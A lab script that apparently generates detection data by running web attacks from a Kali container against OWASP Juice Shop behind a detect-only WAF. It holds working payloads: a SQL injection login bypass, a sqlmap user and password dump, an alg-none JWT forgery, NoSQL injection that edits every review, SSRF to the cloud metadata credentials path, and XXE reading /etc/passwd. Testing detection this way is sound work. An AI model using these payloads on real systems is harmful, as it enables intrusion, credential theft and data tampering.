#!/usr/bin/env bash
# S7 "Juice Shop": web attacks from gd-kali against Juice Shop, through its WAF (gd-waf:3000, detect-only).
# Detected by ET Open rules in Suricata and the OWASP Core Rule Set in the WAF.
# Writes runs/S7/<ts>/ (steps.jsonl, commands.jsonl, kali_ip, juice_ip). Live lab traffic: ask before running.
set -euo pipefail

VM=gd-lab
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
OUT_DIR="${GD_RUN_DIR:-$ROOT/runs/S7/$(date -u +%Y%m%dT%H%M%SZ)}"
mkdir -p "$OUT_DIR"
STEPS="$OUT_DIR/steps.jsonl"; : > "$STEPS"
COMMANDS="$OUT_DIR/commands.jsonl"; : > "$COMMANDS"

vm() { limactl shell "$VM" -- "$@"; }
vm_now() { vm date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }
marker() { vm openssl rand -hex 6; }
ip_on() { vm sudo docker inspect -f "{{(index .NetworkSettings.Networks \"$2\").IPAddress}}" "$1"; }
kali() { vm sudo docker exec gd-kali "$@"; }

# Record a step: run it (a function name plus args), bracket it with start/end and its marker (same as S6).
step() {
  local name=$1 mk=$2 start end; shift 2; start=$(vm_now)
  printf '{"name":%s,"start":%s,"cmd":%s}\n' "\"$name\"" "\"$start\"" \
    "$(declare -f "$1" | python3 -c 'import json,sys; print(json.dumps(sys.stdin.read()))')" >> "$COMMANDS"
  OUT=$("$@" || true)
  end=$(vm_now)
  printf '{"name":"%s","start":"%s","end":"%s","marker":"%s"}\n' "$name" "$start" "$end" "$mk" >> "$STEPS"
  printf '%s' "$OUT"
}

KALI_IP=$(ip_on gd-kali gd-attacker)
JUICE_IP=$(ip_on gd-waf gd-attacker)  # the public face of Juice Shop
echo "$KALI_IP" > "$OUT_DIR/kali_ip"
echo "$JUICE_IP" > "$OUT_DIR/juice_ip"
J="http://$JUICE_IP:3000"
code=$(kali curl -s -m 5 -o /dev/null -w '%{http_code}' "$J/" || true)
[ "$code" = 200 ] || { echo "[s7] gd-juice not answering on $J (got '$code'; make lab-up)" >&2; exit 1; }
echo "[s7] attacker $KALI_IP -> juice $J"

# 1. Recon: nmap's http-enum probes a list of well-known paths (its own URLs and user agent).
#    -sV so nmap sees HTTP on 3000; otherwise it calls the port "ppp" and skips http-enum.
s7_recon() { kali nmap -Pn -sV -p3000 --script http-enum "$JUICE_IP"; }
step recon "" s7_recon >/dev/null
sleep 30  # IP-matched step: room for late indexing before the next step's window starts

# 2. SQL injection login bypass: the email field is pasted into SQL; '-- comments out the password check.
s7_sqli_login() {
  kali curl -s -m 15 -H 'Content-Type: application/json' \
    --data "{\"email\":\"admin@juice-sh.op'--\",\"password\":\"x\"}" "$J/rest/user/login?gdm=$1"
}
MK=$(marker); LOGIN=$(step sqli_login "$MK" s7_sqli_login "$MK")
TOKEN=$(printf '%s' "$LOGIN" | python3 -c 'import json,sys; print(json.load(sys.stdin)["authentication"]["token"])' 2>/dev/null || true)
[ -n "$TOKEN" ] || echo "[s7] warning: login bypass returned no token; steps 5-6 will run unauthenticated" >&2
sleep 10

# 3. Union SQL injection in product search, found and dumped by sqlmap (its own payloads and user agent).
s7_sqli_dump() {
  kali timeout 240 sqlmap -u "$J/rest/products/search?q=apple" -p q --batch --dbms=sqlite --technique=U \
    --level 3 -T Users -C email,password --dump --flush-session
}
step sqli_dump "" s7_sqli_dump >/dev/null
sleep 30  # IP-matched step: room for late indexing before the next step's window starts

# 4. Unsigned JWT: alg "none" and an empty signature, claiming to be another user.
s7_jwt_none() {
  local tok
  tok=$(python3 - <<'PY'
import base64, json
b = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()
print(b({"alg": "none", "typ": "JWT"}) + "." + b({"status": "success", "data": {"id": 99, "email": "jwtn3d@juice-sh.op"}, "iat": 1700000000}) + ".")
PY
)
  kali curl -s -m 15 -H "Authorization: Bearer $tok" "$J/rest/user/whoami?gdm=$1"
}
MK=$(marker); step jwt_none "$MK" s7_jwt_none "$MK" >/dev/null
sleep 10

# 5. NoSQL operator injection: {"$ne": -1} as the review id matches (and edits) every review.
s7_nosql_tamper() {
  kali curl -s -m 15 -X PATCH -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
    --data '{"id":{"$ne":-1},"message":"NoSQL Injection!"}' "$J/rest/products/reviews?gdm=$1"
}
MK=$(marker); step nosql_tamper "$MK" s7_nosql_tamper "$MK" >/dev/null
sleep 10

# 6. SSRF: the server fetches a profile image from any URL; aimed at the cloud metadata address.
s7_ssrf() {
  kali curl -s -m 20 -b "token=$TOKEN" -H "Authorization: Bearer $TOKEN" \
    --data-urlencode "imageUrl=http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
    "$J/profile/image/url?gdm=$1"
}
MK=$(marker); step ssrf "$MK" s7_ssrf "$MK" >/dev/null
sleep 10

# 7. XXE: an XML upload whose external entity reads /etc/passwd (needs safetyMode disabled, lab.yml).
s7_xxe_read() {
  kali sh -c "printf '%s' '<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>' > /tmp/s7.xml \
    && curl -s -m 20 -F 'file=@/tmp/s7.xml;type=text/xml' '$J/file-upload?gdm=$1'"
}
MK=$(marker); step xxe_read "$MK" s7_xxe_read "$MK" >/dev/null

echo "[s7] done: $OUT_DIR"
